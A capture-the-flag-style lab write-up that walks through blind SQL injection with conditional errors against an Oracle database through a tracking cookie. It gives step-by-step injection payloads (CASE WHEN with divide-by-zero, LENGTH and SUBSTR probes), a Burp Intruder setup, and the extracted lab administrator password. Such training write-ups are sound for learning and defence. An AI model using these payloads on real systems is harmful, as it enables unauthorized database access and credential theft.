Lab: Blind SQL Injection with Conditional Errors

**Description:**
This lab contains a blind SQL injection vulnerability in the tracking cookie used for analytics. The database query containing the cookie value runs asynchronously with no direct output in the response. However, you can trigger conditional database errors (like divide-by-zero on Oracle) based on injected conditions to infer query truth. To solve the lab, exfiltrate the administrator password character-by-character and log in.

**Tools Used:**
- **BurpSuite** - For intercepting, analyzing HTTP requests, and automating character extraction via Burp Intruder.

---

### Step 1: Verify Blind SQL Injection Vulnerability

I started by testing the tracking cookie (`TrackingId`) for SQL syntax errors.

* **Initial Cookie Value:**
  ```text
  TrackingId=UgKz1orRXPh9Tcs9
  ```

* **Injecting a Single Quote:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'
  ```

  **Result:** The application returned a custom `"Internal Server Error"` message, confirming an unclosed quote syntax error.

  ![Internal Server Error - SQL Injection Syntax Error](images/internal-server-error.jpg)

* **Injecting Double Quotes to Resolve Error:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9''
  ```

  **Result:** The page loaded normally with no errors, confirming SQL injection is possible.

  ![Normal Output - No SQL Error](images/no-error-all-products.jpg)

---

### Step 2: Confirm Oracle Database

Since database errors are handled as custom HTTP 500 responses, I tested Oracle-specific syntax utilizing the `DUAL` table.

* **Testing Oracle DUAL Table:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT '' FROM dual)||'
  ```

  **Result:** The page loaded normally, confirming an Oracle backend database.

* **Testing Invalid Table:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT '' FROM not-a-real-table)||'
  ```

  **Result:** The application threw an `"Internal Server Error"` as expected.

---

### Step 3: Confirm Database Structure

I tested the existence of the `users` table and evaluated conditions on the `administrator` user.

* **Users Table Existence Test:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
  ```

  **Result:** Loaded normally, confirming the `users` table exists.

* **Triggering Conditional Errors via Divide-by-Zero:**
  On Oracle, we can force an error using `TO_CHAR(1/0)` within a `CASE` statement to verify the presence of the `administrator` user.
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  ```

  **Result:** The server returned an `"Internal Server Error"`. Because `1=1` is true, the `TO_CHAR(1/0)` divide-by-zero division was evaluated, confirming the `administrator` user exists.

---

### Step 4: Determine Password Length

I adjusted the condition in the `CASE WHEN` statement utilizing `LENGTH()` to find the exact size of the administrator's password.

* **Testing Length > 19:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN LENGTH(password)>19 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  ```

  **Result:** Returned an `"Internal Server Error"` (Evaluated to `TRUE`).

* **Testing Length > 20:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN LENGTH(password)>20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  ```

  **Result:** Loaded normally (Evaluated to `FALSE`), confirming the password is exactly **20 characters** long.

---

### Step 5: Extract Password Characters

I used Burp Intruder to systematically extract each character of the password by monitoring for HTTP 500 error responses.

* **Target Cookie Payload:**
  ```sql
  TrackingId=UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
  ```

I sent the request to **Burp Intruder**, setting up a **Cluster Bomb** attack on the character index (1 to 20) and the character guess (a-z, 0-9).

![Burp Intruder Setup](images/intruder-cluster-bomb-nd-repeater-query.jpg)

The attack successfully exfiltrated all 20 characters by identifying which payloads triggered a database error (HTTP 500):

![Intruder Results](images/intruder-result.jpg)

* **Extracted Password:** `qjb57yrmswvzscoqxmoh`

---

### Step 6: Authenticate as Administrator

I logged in using the extracted password.

* **Login Credentials:**
  * **Username:** administrator
  * **Password:** qjb57yrmswvzscoqxmoh

**Result:** Successfully authenticated as the administrator!

![Lab Solved - Administrator Login](images/lab-solve.jpg)
